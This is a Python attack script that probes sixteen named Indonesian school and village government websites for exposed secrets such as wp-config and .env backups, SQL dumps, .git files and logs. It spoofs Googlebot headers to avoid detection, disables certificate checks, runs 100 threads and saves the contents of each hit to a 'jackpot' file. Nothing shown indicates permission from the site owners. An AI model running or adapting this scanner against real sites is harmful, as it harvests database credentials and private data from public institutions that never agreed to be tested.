import http.client
import ssl
import urllib.parse
import random
from concurrent.futures import ThreadPoolExecutor

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

TARGETS = [
    "https://smkn1jakarta.sch.id", "https://sman1bandung.sch.id",
    "https://smkn2malang.sch.id", "https://sman3surabaya.sch.id",
    "https://smkn1semarang.sch.id", "https://sman1yogya.sch.id",
    "https://smkn5bali.sch.id", "https://sman2medan.sch.id",
    "https://smkn1makassar.sch.id", "https://sman1palembang.sch.id",
    "https://desa-sukamaju.desa.id", "https://desa-mekarsari.desa.id",
    "https://desa-cibodas.desa.id", "https://desa-wanasari.desa.id",
    "https://desa-sumberjaya.desa.id", "https://desa-tanjungsari.desa.id"
]

SENSITIVE_PATHS = [
    "wp-config.php.bak", "wp-config.php~", "wp-config.php.save",
    "wp-config.php.txt", "wp-config.old", "wp-config.php.bkp",
    ".env", ".env.bak", ".env.local", ".env.production",
    "application/config/database.php.bak", "app/Config/Database.php.bak",
    "config.php.bak", "koneksi.php.bak", "database.php.bak", 
    "db.php.bak", "conn.php.bak",
    "db.sql", "dump.sql", "backup.sql", "data.sql", 
    "backup.zip", "backup.tar.gz", "backup.rar",
    ".git/config", ".git/HEAD", ".git/index",
    "error_log", "debug.log", "logs/error.log"
]

OUTPUT_FILE = "clah_found.txt"
TIMEOUT = 10
THREADS = 100

def check_target(base_url, path):
    try:
        parsed = urllib.parse.urlparse(base_url)
        host = parsed.netloc
        scheme = parsed.scheme or "https"
        
        url_path = f"/{path.lstrip('/')}"
        full_url = f"{scheme}://{host}{url_path}"
        
        if scheme == "https":
            conn = http.client.HTTPSConnection(host, timeout=TIMEOUT, context=ctx)
        else:
            conn = http.client.HTTPConnection(host, timeout=TIMEOUT)
            
        headers = {
            "User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)",
            "X-Forwarded-For": "66.249.66.1",
            "Accept": "*/*",
            "Connection": "close"
        }
        
        conn.request("GET", url_path, headers=headers)
        resp = conn.getresponse()
        
        if resp.status == 200:
            content_type = resp.getheader('Content-Type', '').lower()
            
            if 'text/html' not in content_type:
                body = resp.read().decode('utf-8', errors='ignore')
                
                if body.strip():
                    body_lower = body[:200].lower()
                    is_error = any(err in body_lower for err in ['<html', '<!doctype', '<body', '<head', 'not found', 'forbidden'])
                    
                    if not is_error:
                        hit = f"\n{'='*60}\n[JACKPOT RAW] {full_url}\nType: {content_type}\n{'='*60}\n"
                        hit += f"{body[:5000]}\n...[TRUNCATED]...\n"
                        
                        with open(OUTPUT_FILE, "a", encoding='utf-8') as f:
                            f.write(hit)
                        
                        print(f"[HIT] {full_url}")
                
        conn.close()
    except Exception:
        pass

def main():
    print("[*] Starting GitHub Actions Scan...")
    open(OUTPUT_FILE, 'a', encoding='utf-8').close()
    
    with ThreadPoolExecutor(max_workers=THREADS) as executor:
        futures = []
        for target in TARGETS:
            for path in SENSITIVE_PATHS:
                futures.append(executor.submit(check_target, target, path))
        
        for f in futures:
            f.result()
            
    print("[*] Scan Complete.")

if __name__ == "__main__":
    main()
